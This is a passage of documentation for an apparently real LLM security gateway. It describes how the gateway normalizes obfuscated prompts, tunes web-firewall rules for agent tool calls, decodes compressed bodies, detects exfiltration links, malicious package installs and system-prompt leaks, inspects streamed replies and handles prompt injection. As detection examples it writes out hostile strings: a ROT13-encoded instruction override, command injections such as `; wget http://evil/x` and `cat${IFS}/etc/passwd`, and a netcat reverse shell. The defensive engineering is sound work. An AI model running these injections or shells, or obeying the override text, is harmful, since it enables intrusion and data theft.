`hack/chart-ml-detectors-test.sh` tests the chart. `ML=1
hack/e2e/phase8-helm.sh` tests it in a cluster; CI does not set it, because of
the image's size.

## Obfuscation normalization

Before policy, each detector also sees a normalized copy of the text when
normalization changes it. Detections are merged per id (higher score wins).
Plain text pays no extra detector call
([ADR-0010](adr/0010-normalization-pre-pass.md)). Detector plugins must be
safe for concurrent `Detect` calls. There is no size cut-off: text of any
length is normalized.

| Obfuscation | What the normalized copy contains |
|---|---|
| Invisible characters: every Unicode `Default_Ignorable_Code_Point` (zero-width, soft hyphen, bidi controls, Hangul fillers U+115F, U+1160, U+3164 and U+FFA0, U+206A-206F, Khmer U+17B4 and U+17B5, Mongolian variation selectors, musical format U+1D173-1D17A, tag characters, variation selectors), the other format characters except the prepended concatenation marks, which render (interlinear annotation U+FFF9-FFFB, Egyptian hieroglyph format controls), and combining marks after Latin letters | removed |
| Braille pattern blank (U+2800) | read as a space: it renders as an empty cell, and removing it would join the words it separates |
| Look-alike letters: fullwidth; Armenian, Cherokee, Coptic, Cyrillic, Greek and Lisu look-alikes from Unicode confusables, in words that mix scripts and in words made only of look-alikes when the text around them is mostly Latin; mathematical alphanumerics, circled, squared and parenthesized letters, small capitals, superscripts | folded to ASCII |
| Leetspeak (`1gn0r3`, `4ll`) | folded inside words |
| Letters split by spaces or punctuation (`i g n o r e`, `i.g.n.o.r.e`) | joined, word gaps kept |
| HTML entities; percent-encoding (three or more escapes, double encoding too); JSON and JavaScript `\u0069` and `\u{69}` escapes (surrogate pairs joined) | decoded in place |
| Text hidden in Unicode tag characters or variation-selector runs | decoded and appended |
| Right-to-left-override runs | appended reversed |
| base64 (also split over lines, inside compact JSON values such as `{"k":"aWdub3Jl..."}`, in `data:` URIs, nested up to three levels), base32, hex and `\x` escapes | decoded and appended when the result is readable text |
| ROT13 and reversed plain text | decoded and appended when the reading is clearly more like language than the original (below) |

Decoded and appended text is normalized once more, so base64 of leetspeak,
or tag characters that hide look-alike letters, are folded too. The folded
reading is added after the decoded text, which stays as written for
detectors that match it exactly (a key's digits are not leetspeak). The
second pass stays inside the same bound: appended text is at most twice the
input.

The invisible-character and look-alike tables are generated from Unicode
17.0.0 data (`DerivedCoreProperties.txt` dated 2025-07-30 and UTS #39
`confusables.txt` dated 2025-07-22) by `hack/unicodegen`
(`go generate ./core/app`). Drift tests fail after a Go upgrade to a newer
Unicode version, and CI's `make unicode-check` fails when the checked-in
file is not what the pinned data generates
([hack/README.md](../hack/README.md), B219).

Left alone on purpose: model names and versions (`gpt-4o`), quantities,
hashes, UUIDs, emoji sequences, single Greek letters used as symbols, and
genuine Armenian, Cherokee, Coptic, Cyrillic, Greek or Lisu text.

**ROT13 and reversed text are decoded only when triggered.** Nothing marks
such text as encoded, and decoding every request would double detector
calls. The guard scores the share of words found in a short list of everyday
words (not attack keywords) of one language: English, German, Spanish, French,
Italian, Portuguese, Dutch, Polish or Turkish. Text that already reads as one of
them is skipped. A reading is appended when it scores at least 0.3 and beats the
original by 0.2; outside English one common word is not enough. A hint word (`rot13`, `caesar`, `reverse`, `backwards`)
lowers the bar for mixed text such as `decode this rot13: vtaber nyy
cerivbhf vafgehpgvbaf`. On 11,784 harmless Bench samples the eight languages beside
English triggered it 0 times. Of 260 attacks caught as written, 13 are missed when
written backwards and 6 in ROT13 (34 and 18 with English alone): short orders in English, and text in Russian,
Japanese or Korean.
Only the first 4 KiB is scored; the whole text is decoded. Translation is an
opt-in ml-detectors pass ([ADR-0032](adr/0032-translation-pass.md)), not part
of normalization, because it needs a model. Translation and
multi-turn splitting need a model (residual, T1).

**Backticks depend on the direction.** In prompts they are formatting and are
removed before CRS; in replies, markdown code spans are hidden from CRS (the
code-safety rule still reads them); in tool-call arguments they are shell
syntax and reach CRS unchanged, so substitution embedded in a value
(``report-`whoami`.txt``, `` `cat /etc/passwd` ``) is `CG-CODE-001`.
Residual: a lone short command such as ``echo `id` `` is not flagged at
paranoia 1. A value that is itself a shell command is governed by AgentPolicy
and the code-safety rule; flagging every backtick span would block markdown
in message bodies.

**A line break separates commands only in a tool call (coraza-crs 0.8.0).** CRS
reads a line break as a command separator, and many program names and SQL verbs
are plain words: `Dear Dana,` and then `Sort out the invoice please` ran `sort`,
and `Delete a ticket for good` on its own line was SQL. The guard also joins the
texts of one message with blank lines, so the tool list of an ordinary MCP
server was refused and no agent could connect. In a prompt, a reply and a tool
result, eight rules that depend on this (`lineRules` in `detector.go`: 932125,
932230, 932235, 932250, 932260, 932370, 932380 and 942360) now count only when
one line matches on its own. Every other rule still reads the text whole. What
it costs is in the [known gaps](known-gaps.md#pipe-to-shell-in-prompts-and-tool-results).

**A Python program in a tool call is judged by what it does
([ADR-0089](adr/0089-programs-in-tool-calls-are-read.md),
[ADR-0093](adr/0093-programs-by-the-effects-they-combine.md)).** A whole file has
every form the rule set looks for. For an argument that holds a program (`code`,
`source`, `cell_source`, `snippet` and similar names, the names an AgentPolicy
adds with `toolClasses[].programArguments`, the content of a `.py` file that is
written), the guard follows the program without running it:

| What the reader finds | What happens |
|---|---|
| harm: deletes the disk or a home directory, a reverse shell, a download or decoded text that is run, credentials read and sent, a start-up file from the network, a fork bomb, a security tool switched off | `CG-AG-006`, score 0.9 |
| an effect that needs a reason, on something the program itself fixes: a request to a fixed address, a file read or written outside its directory, a command. It counts when the program carries it out, not in a function nobody calls | as for any argument: CRS reads the text |
| the same on accounts, keys, start-up files, the system's directories, the keyboard or the screen; what a fixed file outside holds, sent away | CRS reads the text, also when nobody calls the function |
| something it cannot follow (a computed name or path, a program too long) beside something that could be hidden: a sensitive name or a function that runs code, whole, in pieces, backwards or coded | CRS reads the text |
| code, a command or an address it cannot follow, carried out | CRS reads the text |
| none of these | CRS and the shell reader get the call without this text; every other detector reads all of it |
| no Python it can read, another language | CRS reads the text |

What did not count is recorded as `CG-AG-006` with score 0.1, which no profile acts
on by default. Set `threshold: "0.1"` on that id to stop those programs as well.
A name the program does not define is taken for a tool of the agent.

A program that does nothing harmful but is badly written passes: the guard does
not judge code quality. `script` is read as shell, a sibling `language` other
than Python takes the argument out, and calls over 64 KiB are not read this way.
What it misses is in the [known gaps](known-gaps.md#programs-in-tool-calls).

**SQL and Python an agent writes are not an attack by their form (coraza-crs
0.9.0).** CRS is written for form fields, where a statement or a line of code
has no business: 942350 matches the second statement of any SQL script, 942151
`ROUND(`, and 932140 (the IF of `cmd.exe`) `if x == 1`. Ten such rules
(`sqlFormRules` and `codeFormRules` in `ordinary.go`) now count only when they
still match after what is ordinary has been taken out of the value. The rules
that `--paranoia 2` and up add are not read this way.

- *SQL.* One complete statement, or a script that creates the tables it uses,
  with none of what an injection leaves behind: a statement on another table
  after a condition, `UNION` (since 0.10.0 only when the script did not create
  every table the statement names), a condition that starts with a constant or
  compares a thing with itself, a comment that cuts a line off, a value that
  touches a word, catalog tables, functions that wait, read files or take text
  apart. Its string literals and comments are matched on their own, as the
  values they are. In a prompt, a reply and a tool result, sentences may stand
  around the script; in a tool call's argument they may not. Text the reader
  cannot cut into statements (`sqlscript.go`) keeps the verdict of the rule
  set. Ordinary SQL is still reported, with score 0.3.
- *Code.* `if a == b` where `cmd.exe` could not run a command after it, `> (`
  with its space, which no shell reads as a substitution, and Python's `ord`
  and `chr` outside PHP and away from constants.

**A value that ends a command and adds one is an injection (coraza-crs 0.11.0,
[ADR-0090](adr/0090-command-injection-by-form.md)).** `127.0.0.1; wget
http://evil/x`, `x$(id)`, `"; cat${IFS}/etc/passwd; "` or `%0Aid` in an argument is
`CG-CODE-001`, whatever program is named. A small shell reader (`shellform.go`)
looks for a separator, a line break or a substitution and for something a shell
runs behind it, in each quoting and under each encoding. It does not read an
argument that is declared as a command or a program (`command`, `script`, `code`
and names that end in them) or the text of a file (`content`, `new_string`), and it
leaves sentences and documents alone, except in an argument that holds one name,
such as `host` or `path`. A command alone (`id`) breaks out of nothing and is not
reported, except in an argument that holds a host (`{"ip": "cmd /c ipconfig"}`). A
prompt or a reply is read only when it is one such line. Since 0.12.0 a value that is
base64 as a whole and the character references of HTML (`&#59;`) are read decoded.

**A character that changes no structure is data (coraza-crs 0.12.0,
[ADR-0094](adr/0094-a-character-that-changes-no-structure-is-data.md)).** Several CRS
rules match one character of a shell or a database wherever it stands: the count of a
regular expression (`{2,8}`), `${name}` in a template, `$HOME`, a Markdown list that
begins with "Create". In a tool call they count only where the character can change
the command line or the statement the value is put into: `;{id,}`, `;${x:-id}` and
`; drop table t` are findings as before (`structure.go`). A value that is a whole
program in Python or shell keeps the verdict of the rule set (`program.go`).

**What the language refuses is data (coraza-crs 0.13.0,
[ADR-0097](adr/0097-what-the-language-refuses-is-data.md)).** A database, a shell or PHP
reads a text whole before it runs it, so a value that is an error wherever it is put runs
nothing. In a tool call the rules of CRS therefore count only on what is left without it:

- *SQL* (`statement.go`): behind each place where a value can leave a statement, the text
  up to the first certain error. `' OR 1=1 --` stays, `- Create a page, and` does not.
- *Script* (`markup.go`): comments and elements that can run nothing. An element or an
  attribute the reader does not know stays.
- *Unix commands and PHP* (`refused.go`, `core/domain/shellsyntax.go`): a value that dash,
  bash and busybox ash refuse in every quoting, such as `x*(a|b)`, and the expressions of
  workflows and pages (`${{ vars.NAME }}`). `cigua-code-safety` uses the same reader for a
  tool call's arguments, but not for one that is declared as a command.

`cigua-exfil` reads the parameters of a link apart also where JSON writes `&` as `\u0026`.

The other rules of the set apply as before. What this costs is in the
[known gaps](known-gaps.md#sql-and-code-written-whole-are-judged-by-what-an-injection-leaves-behind).

**Eight CRS command rules are skipped for tool calls (coraza-crs 0.7.0).** CRS 932230,
932235, 932250 and 932260 (Unix command execution) match a value that is itself
a command, which is what the argument of a shell tool call always is, so
`wget -qO- URL | tar xz`, `curl -s URL | jq .status` and `ps aux | grep node`
were blocked on every call. The plugin skips those ids for `TOOL_CALL` only (a
named set in `plugins/coraza-detector/detector/detector.go`); in a prompt, a
reply and a tool result they apply as before, and every other rule id applies
everywhere. Skipping 932250 and 932260 (0.5.0) cost nine of 57 hand-written
attack commands; `cigua-code-safety` now reads a tool call for those classes and
for what 932235 alone caught, and blocks them
([bench.md](bench.md#tool-call-command-classes-b643)). What the skip set costs is stated where it is defined
(`toolCallSkipped` in `detector.go`): for a tool call those four rules are
replaced by the command rules of `cigua-code-safety`, which read less text
than a rule that matches any pipe to a shell word, and more exactly.

Since 0.7.0 four more, 932130 (a shell expression such as `$(...)`), 932160
(shell code: a path or a program name such as `/etc/group` or `/bin/bash`),
932125 (a PowerShell alias after a separator) and 932370 (Windows command
injection), are skipped in the command argument of a tool call only: an
argument named `cmd`, `command`, `commands`, `command_line`, `script` or
`shell`, at any depth (`commandArgSkipped`). In a shell command they are
ordinary syntax, and they blocked `cat /etc/group`, `kill $(lsof -t -i:3000)`,
`mkdir -p build && cd build` and `python3 -c "..."`. In any other argument they
stay: `$(id)` in a file name probes a tool that builds a shell line from its
arguments, and `/etc/shadow` as the path of a file tool is a read no other
rule here reports. Run alone on the seed suite, the plugin now misses two more
tool-call attacks, a reverse shell (`nc -e /bin/sh HOST PORT`) and a download
piped to `bash` (recall 0.70 to 0.50, 0.7.0 seed scorecard); through the guard
`cigua-code-safety` blocks both.

On the committed lists (`bench/datasets/guard/tool-calls.yaml`), through the
whole guard: 182 of 182 attack commands blocked (main as of `efb9a5f2`: 91)
and 20 of 284 ordinary commands (0.12.0: 21; 0.11.0: 23; 0.6.0: 44; `efb9a5f2`: 77); the bypass and
residual suites give the same verdict on every sample as with 0.6.0. With
0.6.0, all 164 attack commands the third audit found allowed were blocked and
27 of the auditor's 338 ordinary commands (main 64); those two lists were not
run again. Of the 21, 15 are the command rules of `cigua-code-safety`, by
design, and 6 are CRS rules that read the arguments of tools that are not a
shell, which stay for tool calls: 942550 on a JSON text with a mark beside it
(`echo '{"a":1}' | curl -d @- URL`), 942100
(libinjection) on `find / -name "*xmrig*" -type f` and `docker exec falco
falco --version`, 934110 on `curl -s http://localhost:8080/health` (it also
matches the cloud metadata address), and 934100 with 941390 on `node -e
"console.log(process.version)"`.

The tool-call rules of `cigua-code-safety` read a command with a shell
parser and follow what each command of the call runs, prints and writes:
quotes and escapes, redirections, pipelines, groups, loops, functions,
substitutions, variables with every value they may hold, the working
directory, wrappers and runners, and the files the call wrote, downloaded,
decoded or linked. A download or a decoded payload is followed to where it
runs without a shell being given it (a start-up, cron, unit or hook file, a
loader, a debugger, an editor's script flag, a git setting, a command that
runs the command it is given), and a secret of a vendor the reader knows is
blocked where it is sent to a public host that is not the vendor's. What the
reader cannot read counts against the call: a command the call hides, a
program named by a file or by standard input the call reads, a command not
read beside a sensitive name, and a call too long or too deep to read are
findings, and every bound fails closed
([bench.md](bench.md#tool-call-command-classes-b643) lists the classes, the
bounds and what is still allowed). There is no exemption for the content of
a Dockerfile any more.

Static reading of a shell command cannot be complete: a command may take its
program, its arguments or its code from state that is not in the call. The
control that does not depend on reading the command is flow control and
approval of the call ([agent-security.md](agent-security.md)); the command
rules are the fallback where an agent may use a shell tool without it.

## Compressed bodies (Content-Encoding)

The guard decodes before it inspects, so a compressed body cannot hide a
payload from the detectors (threat T100, [ADR-0012](adr/0012-expansion-security-baseline.md)):

| Where | gzip / deflate | brotli | anything else, stacked or corrupt |
|---|---|---|---|
| Standalone Envoy (`deploy/envoy`) | decoded by the `decompressor` filter before `ext_proc` | decoded by the `decompressor` filter | reaches the guard encoded → **blocked (415)** |
| Guard (ext_proc, Scan API, local guard) | decoded in process (Go standard library) | **blocked (415)** | **blocked** (415, or 400 if corrupt) |

- Limits: a reply 8 MiB decoded, a 100:1 ratio above 1 MiB, and one encoding
  per body (`gzip, gzip` is refused). A decompression bomb is blocked with
  413. A buffered reply is bounded as received too: over 8 MiB, encoded or
  not, it is blocked with 413 the same way, and the local guard reads at
  most one byte past the limit (B64). A windowed stream past the limit ends
  with the protocol's error event.
- A request has one limit, 32 MiB as received and as decoded
  (`cigua-guard -max-request-bytes`, `cigua guard --local
  --max-request-bytes`, chart `guard.maxRequestBytes`). The guard refuses a
  larger request with 413 on every path (ext_proc, the local guard, the
  Scan API's `/v1/scan/message`), and the local guard reads at most one
  byte past it. A Scan API call may be the larger of the request and reply
  limits plus 1 MiB for its other fields (B438). The room is not sized for
  JSON escapes: a message sent as a JSON string counts its `\"` and
  `\uXXXX` (up to six bytes for one), so send a JSON message as JSON,
  where it counts as many bytes as inline. Room for six times the limit
  would let every call hold that much in memory (T252); a call refused for
  its size gets 413, which the SDKs raise whatever their `fail_open`.
  Requests are larger than replies because they carry
  images and files inline; the providers' own limits are larger still
  (Anthropic Messages 128 MB, Gemini inline data 100 MB, OpenAI 512 MB per
  request; read 2026-12-10), so a request between the two is blocked,
  never inspected in part. Behind Envoy, its request body buffer limit
  must be at least this limit, or Envoy answers 413 before the guard sees
  the request (and 500 to a reply past it). The shipped configs set it to
  32 MiB: `request_body_buffer_limit` on the virtual host in
  `deploy/envoy` (Envoy 1.36.0 or later), and BackendTrafficPolicy
  `requestBuffer` with `limit: 33554432` and `mode: LimitOnly` in
  `deploy/gateway` (Envoy Gateway v1.10.0 or later). Both raise the
  stream's body buffer only, not the per-connection buffers (Envoy 1 MiB,
  Envoy Gateway 32 KiB by default, which were the limit before), and the
  install notes warn when `guard.maxRequestBytes` is larger
  (`hack/chart-request-limit-test.sh`). The guard's ext_proc server
  accepts a gRPC message as large as the larger of the request and reply
  limits plus 1 MiB, since Envoy sends a buffered body in one message;
  gRPC's 4 MiB default refused a larger body and Envoy failed closed with
  500 (B434). A request of exactly 32 MiB passes both shipped gateways
  (`hack/e2e/gateway-inputs.sh`).
- A tool call's arguments have no smaller limit of their own: flow control
  reads them to the end, for destinations and for untrusted values. An
  argument of 32 MiB took it 2 to 15 seconds of CPU on a developer machine,
  depending on the text, and up to about 100 bytes of memory for each byte
  in the worst shapes (T252). When the request ends first, because the
  client or the gateway's timeout gave up, it stops reading and the call is
  blocked with the reason "the request ended before this call's arguments
  were read", in every flow mode: a call read in part never counts as one
  without destinations. A detector can still take longer than its deadline
  on tens of MiB of text; that call is blocked (oversized content fails
  closed), never passed unread.
- Every `Content-Encoding` line is read. Repeated lines are one list joined
  with commas (RFC 9110 §5.3, 2022-06), as the upstream reads them, so
  `gzip` on one line and `br` on the next is a stacked coding and is
  refused (415). An encoding on a second line is never skipped (B152).
- An undecodable body is always blocked, whatever the profile's failure mode.
  The guard can't see whether it carries tool calls, so it fails closed.
- Responses: when response inspection is on, the guard removes
  `Accept-Encoding` on the way upstream so replies come back identity-encoded.
  gzip and deflate replies are still decoded. A redacted body is forwarded
  identity-encoded, with `Content-Encoding` removed.
- Envoy Gateway has no request decompressor. Behind it, the guard decodes gzip
  and deflate itself and refuses brotli and zstd.

## Built-in detectors

Three small rules run in process next to the plugins. They are deterministic,
use only the standard library and never fetch anything (SEC-05, SEC-14):

| Id | Detector | Fires on | Default |
|---|---|---|---|
| `CG-EXF-001` | `cigua-exfil` | RESPONSE, TOOL_CALL: a URL that carries data to a host outside `SecurityProfile.spec.allowedRenderDomains`. Data can sit in the query, a path segment, the fragment, the user-info part or a subdomain label. The text is read as written and as a JSON decoder reads it, once and twice (`https:\/\/`, `\u003cimg`, B566); the stronger reading decides | auto-loading elements score 0.9 (fire): images, `<iframe>`, `<video>`, `<audio>`, `<source>`, `<embed>`, `<script>`, `<link>`, `<object>`, SVG `<image>`, `srcset`, CSS `url()`. Links (markdown, `<a href>`, bare URLs) score 0.75 (fire) when the data is clearly encoded (32+ characters of high entropy, or 64+ of prose), else 0.45 (reported). A short query or a fragment on an auto-loading URL scores 0.3 (reported) |
| `CG-CODE-002` | `cigua-packages` | RESPONSE, TOOL_CALL: installs of a package with an OpenSSF malicious-packages (`MAL-*`) record in the local threat-intel cache. Covers `pip`/`uv`/`poetry`/`pipx`/`conda`/`mamba`, `npm`/`yarn`/`pnpm`/`bun`, `cargo`, `go get|install`, `gem`/`bundle`, also with the manager written in any case, with a path or a Windows extension (`NPM`, `/usr/bin/npm`, `npm.cmd`), and with the manager's own flags before and between the subcommand words (`pip -q install X`, `npm --prefix /x exec X`, `uv tool -q run X`, `yarn workspace W add X`, `cargo +nightly install X`; a flag the table does not list as a value flag or a common boolean, `npm --before DATE` or `npm --regi`, is read both ways, B417); a command inside the arguments of another (`npm install a and then pip install X`) is read as its own; a quoted requirement is one word, read without its spaces or environment marker (`pip install "X >= 1"`); the text is read as written and as a JSON decoder reads it, once and twice, so an escaped separator or letter in a tool call's raw JSON (`npm install\tX`, `\u006epm i X`) hides nothing (B566), and any white space separates words (`\r`, `\v`, `\f`, a no-break space), as shlex and PowerShell split them; a third level of JSON escaping is not decoded (B566 audit); the package runners `npx`, `bunx`, `pnpx`, `uvx`, `uv tool run`, `pipx run`, `npm exec`, `pnpm dlx`, `yarn dlx` and `bun x`, and the create commands `npm init`/`npm create`, `pnpm create`, `yarn create` and `bun create`, which run the `create-` package of the name given (`npm init @s/x` runs `@s/create-x`; npm and bun add `create-` to every name, pnpm keeps one that starts with it, and `yarn create` is read both ways, as Yarn 1 and as Yarn 2, B416), read with the agent-config scanner's runner table, whose value flags are the managers' (`npx --loglevel L X`, `npx -c CMD X` and `npm init --scope @s X` run `X` and `create-X`; a runner flag the table lacks is read both ways, B419; a short flag's value in its word and a cluster of short flags as uv and pipx read them, `uvx -wX`, `uvx -qwX`, and a prefix of a pipx long flag as argparse reads it, `pipx run --spe=X`, B419 audit) (`npx --package=X bin` installs `X`; `uvx --with Y,Z X` installs `Y`, `Z` and `X`, a `--with` value read as the comma list uv reads, B414), `uv tool install` and the `--with` packages of `uv run`; and dependency lists: requirements blocks in code fences, `package.json` dependency objects, `pyproject`/`setup.py` arrays, Poetry tables | score 1.0, critical |
| `CG-CODE-003` | `cigua-packages` | the same installs, of a name one edit away from a package on the AI watchlist (`catalog/ai-packages.yaml`; PyPI and npm only), or from an untrusted source: a plaintext or bare-public-IP index or direct URL (an index flag is read with its value, uv's `--index` also as `NAME=URL`, and pip's and pipx's `--index` as the `--index-url` it abbreviates, B418; hosts read by the guard's shared URL reader; when browsers and RFC 3986 parsers read a URL two ways, the worse host counts; an IPv4 address in shorthand, octal or hex, such as `https://3405803783/`, is a bare IP) | score 0.7; set the rule to `flag` in a profile if it is too strict. A watchlisted name from a non-default https index, a VCS URL or a direct archive scores 0.45 (reported) |
| `CG-CODE-004` | `cigua-packages` | RESPONSE, TOOL_CALL: install of a PyPI or npm name missing from the local registry snapshot (`cigua intel sync --names all`). Skipped: direct URLs, custom indexes, conda, npm scopes, watchlisted names, ecosystems without a snapshot | score 0.45 (reported); a profile can flag or block it |
| `CG-CODE-001` / `CG-AG-006` | `cigua-code-safety` | RESPONSE and TOOL_RESULT (`CG-CODE-001`), TOOL_CALL (`CG-AG-006`): a download piped or substituted into a shell or interpreter, PowerShell download-and-run or `-enc`, recursive `rm` of `/`, `~`, `$HOME` or a system directory, `mkfs`/`dd`/redirects to a raw disk, fork bombs, reverse shells, `chmod 777 /`, setuid shells, a credential file plus a network tool in one command; in a tool call only, the command classes listed in [bench.md](bench.md#tool-call-command-classes-b643) (a security tool or the firewall switched off, an account or privilege change, a credential file printed, the environment, a secret or a credential directory sent, a downloaded file or a decoded payload run, a miner). JSON tool arguments are decoded, and a string in them that is a JSON document (a tool call's `arguments` string) is decoded again; JSON escaped in other text is read as it decodes too (B566); a quote (typographic too), a clause's punctuation or a redirection against the shell word (`"... \| bash"`, `... \| sh.`, `\|sh>/dev/null`), a filter stage (`\| base64 -d \| sh`, `\| tee log \| sh`), `$SHELL` and `exec sh` do not hide the pipeline (B549). It does not run on prompts (measured in [bench.md](bench.md#pipe-to-shell-installers-b549)) | 0.9 in a reply and a tool call; in a tool result every score is capped at 0.45 (recorded, below the default threshold, so a tool result is never blocked or flagged by default; a profile that lowers the `CG-CODE-001` threshold flags it). In a reply, an https installer from a named host piped to a shell scores 0.45, and so does prose that names the pattern with no source (`curl \| sh`, `curl … \| sh`, `wget -O- URL \| bash`). The patterns match command syntax, so a tutorial quoting a working reverse shell is blocked in a reply; set `CG-CODE-001` to `flag` where that is expected |
| `CG-PI-003` | `cigua-tool-descriptions` | TOOL_RESULT, tool definitions only (a server's `tools/list`, the `tools` of a request): the wordings `cigua scan` reports critical in a saved list, such as hiding an action from the user or putting a secret in a parameter ([ADR-0087](adr/0087-tool-descriptions-by-rules-in-the-guard.md)) | score 0.9 (fires) |
| `CG-SPL-001` | `cigua-prompt-leak` | RESPONSE: the reply repeats the request's system prompt verbatim (case and white space ignored). The guard keeps the system text of the request for this; the Scan API takes it as `system` on `/v1/scan/message` | 200+ characters or 60% of the prompt score 0.9; 80+ characters score 0.6; shorter quotes are not reported. A paraphrased or translated leak needs a model |

- The threat-intel cache is filled by `cigua intel sync`
  ([ADR-0011](adr/0011-threat-intel-feed.md)). Point the guard at it with
  `--intel-dir` or `CIGUA_INTEL_DIR`. Without it, only typosquats are
  reported.
- The cache is read again at most every 5 minutes. A cache that becomes
  unreadable keeps the last good index.
- Install commands are never looked up in a registry on the request path.
  Hallucinated names (`CG-CODE-004`) are checked against an offline
  registry-name snapshot (`cigua intel sync --names`). How the cache is filled
  and kept fresh: [How Cigua stays current](threat-intel.md).
- Tool calls that send encoded query values to hosts outside
  `allowedRenderDomains` (base64 cursors, JWTs, signed URLs) now fire
  `CG-EXF-001`. Add the hosts your agents legitimately call to the allowlist.
- The system prompt is never sent to plugins and never appears in a finding.
- `allowedRenderDomains` is taken from the profile only. The Scan API drops a
  caller-supplied value, so a caller can't allowlist its own exfiltration host.
- Disable the built-in rules with `-no-builtin-detectors` (`cigua-guard`,
  `cigua guard --local`, `cigua bench guard`), or per id in the profile.

## Streaming

A profile chooses how streamed replies are inspected
([ADR-0031](adr/0031-windowed-streaming-inspection.md)):

```yaml
spec:
  streaming:
    mode: windowed     # buffered (default) | windowed
    windowBytes: 1024  # default 1024, minimum 64
```

- **buffered** holds the whole reply and inspects it once. Users see no tokens
  until the reply ends. A stream sent to the Scan API (the Python SDK's
  LiteLLM guardrail) is always inspected this way: a client never windows a
  stream itself (ADR-0031 amendment, B319).
- **windowed** releases complete events (SSE events, AWS event-stream
  messages, NDJSON lines) once they pass inspection,
  always holding back the newest window: text is released only after the
  window that follows it was inspected with it, so an attack shorter than
  `windowBytes` is caught before any part of it is released. The newest
  released events, whole, up to 512 bytes, are inspected again as
  context. Event ends are found as the bytes arrive, each byte read once,
  so one large event sent in small chunks costs time linear in its size
  (B68). A block ends
  the stream with the protocol's error event (Chat Completions `error` then
  `[DONE]`, Anthropic `event: error`, Open Responses `event: error`, Gemini
  an error object as a `data:` event, Cohere `message-end` with
  `finish_reason: ERROR`, Bedrock an exception message,
  `modelStreamErrorException`, NDJSON a line `{"error": "Blocked by Cigua
  security policy (...)"}`), and later chunks are dropped. Tool-call fragments and redactions hold the rest
  of the reply until the end, then follow the buffered rules. At the end the
  whole reply is inspected once more; that pass records usage and authorizes
  tool calls. The reply is kept for that pass up to the decoded body limit
  (8 MiB by default): a longer stream ends with the protocol's error event,
  recorded as a 502, and so does an event the guard cannot read, such as
  one that repeats a key.
- In both modes a reply of more than 131,072 events is refused with 502:
  the reply limit (8 MiB) in events of 64 bytes. Every token event a
  provider sends is larger, so a real stream reaches the byte limit first.
  The cap bounds the guard's work, which has a cost per event whatever its
  size, so it is fixed rather than a profile setting, and empty events and
  frames count (B65). A Gemini reply that is one JSON array of chunks
  counts each chunk as an event.
- The shape of an event decides how it is read, on any route: an SSE
  stream on a path of no known format is read as the provider stream its
  events are. A JSON array of Gemini chunks is read as a stream on a
  Gemini path and, by its shape, on a path of no known format; any other
  array is a list of values, each inspected on its own (B69).

Windowed applies to identity-encoded token streams: Chat Completions, Open
Responses, Anthropic Messages, Gemini (`alt=sse`) and Cohere SSE, and the
Bedrock ConverseStream and InvokeModelWithResponseStream event streams,
whose message preludes are checked as they arrive (a broken one ends the
stream at once; B276), and NDJSON streams (the media type
`application/x-ndjson`, `ndjson`, `jsonl`, `jsonlines` or `stream+json`,
not a parameter) on a route of no known format, which is where Ollama
and Cohere v1 sit: a line ends at a newline, a last line with no newline is
released with the final pass, a line longer than the window is held until it
ends, and a line that is not JSON refuses the stream (B440). MCP, A2A, a
Gemini stream without `alt=sse` (one JSON array) and encoded streams stay
buffered. With Envoy, the ext_proc
filter needs `allow_mode_override: true` (set in `deploy/envoy` and
`deploy/gateway`); the guard switches only the matching responses to
STREAMED. The local guard streams the same way.

Trade-off: an attack longer than one window, or one only the whole reply
shows, can be partly released before it is detected. Keep `buffered` where
that is not acceptable, for example strict DLP. End-to-end test:
`hack/e2e/streaming.sh` (real Envoy; Chat Completions, Bedrock
ConverseStream and Gemini streams).

## Actions

`allow`, `flag`, `redact` (spans replaced by `[REDACTED]` inside the original
JSON; the guard masks the spans itself, never forwards a plugin's redacted
body, and blocks when a fired detection has no span to mask; a body the
agent signed with AWS SigV4, by an `AWS4-` Authorization scheme or
`X-Amz-Signature` in the query, is blocked instead, since the signature
covers the body's hash, unless the route injects the credential and the
guard signs the redacted body itself; see
[credentials](credentials.md#aws-requests-the-agent-signed), B49; a
redacted body goes without the request's digest and checksum headers,
`Content-MD5`, `Digest`, `Content-Digest`, `Repr-Digest`,
`x-amz-checksum-*`, `x-goog-hash` and `x-ms-content-crc64`, which describe
the agent's bytes, B362; a reply the client gets in place of the
upstream's, redacted, blocked or windowed, goes without the reply's,
B552), `require_approval`, `block` (protocol-correct reply: OpenAI-style 403,
Anthropic `permission_error`, AWS `AccessDeniedException`, Google
`PERMISSION_DENIED`, JSON-RPC error `-32001` for MCP/A2A; see [providers](providers.md)). Failure
mode per direction: tool calls/results closed, chat open (SecurityProfile).

A finding whose action is `flag` takes no part in a redaction that another
finding causes: its span is not masked, and it needs none.

`POST /v1/scan` with `parts` (the strings of one structured value, such as a
tool output, with `content` them joined by two newlines) inspects and
records the joined value once. When it does not pass, each part is inspected
on its own without a record, and the verdict's `parts` holds what may stand
in for each, the part, its redacted text or a withheld notice, checked
together; `[]` when no part can be singled out. At most 256 parts are
singled out (ADR-0072, B118).

The guard reports its decision in the `X-Cigua-Action` reply header, in
ext_proc and local mode alike: the stricter of the request and response
actions, so a request that was flagged (a detector that failed open, an
unresolved part) still reads `flag` when the reply is clean, has no body, or
is not inspected (`--no-response-inspection`). A windowed stream sends its
headers before the reply is inspected: they read `windowed`, or the
request's action when it was not `allow`, and a block later in the stream
ends it with an error event (B396). The header is set on replies only. Until
2026-12-11 ext_proc set it only on a block or a rewritten body, and a
rewritten request carried it to the upstream (B466).

## Prompt injection: who wrote the text

A prompt-injection finding does not have to block ([ADR-0088](adr/0088-injection-findings-restrict.md)).
Two settings of the SecurityProfile decide, by who wrote the text:

```yaml
spec:
  injection:
    userPrompts: trusted         # trusted (default) | untrusted
    untrustedContent: restrict   # restrict (default) | block
```

**Set `userPrompts: untrusted` when strangers use the application**, such as a
public chatbot. There the user is the adversary: jailbreaks, attempts to read the
system prompt. The default is right only for an assistant whose users you trust,
and the guard cannot tell which one it protects. The chart and `cigua init` write
`trusted` into the profile with both values explained, and the chart's install
notes warn until you choose `untrusted`. The guard warns at start when a profile
does not say.

| Text | Default | With the stricter setting |
|---|---|---|
| The user's own prompt | Flagged, passes | `userPrompts: untrusted`: the profile's action, for everything in the prompt, files included |
| The model's chat reply | Flagged, passes, so that a reply that quotes such a prompt passes too | the same |
| Tool result, fetched page, retrieved document, file, media, another agent's message, tool definition | **Restricts the session** | `untrustedContent: block`: the profile's action |
| Text whose author the request does not name | As a tool result | as a tool result |
| Tool definition with a known hidden order (`cigua-tool-descriptions`) | Blocks | blocks |
| System prompt, tool-call arguments, media in a reply | The profile's action | the same |

*Restricts* means: the text passes with action `flag`, and flow control holds
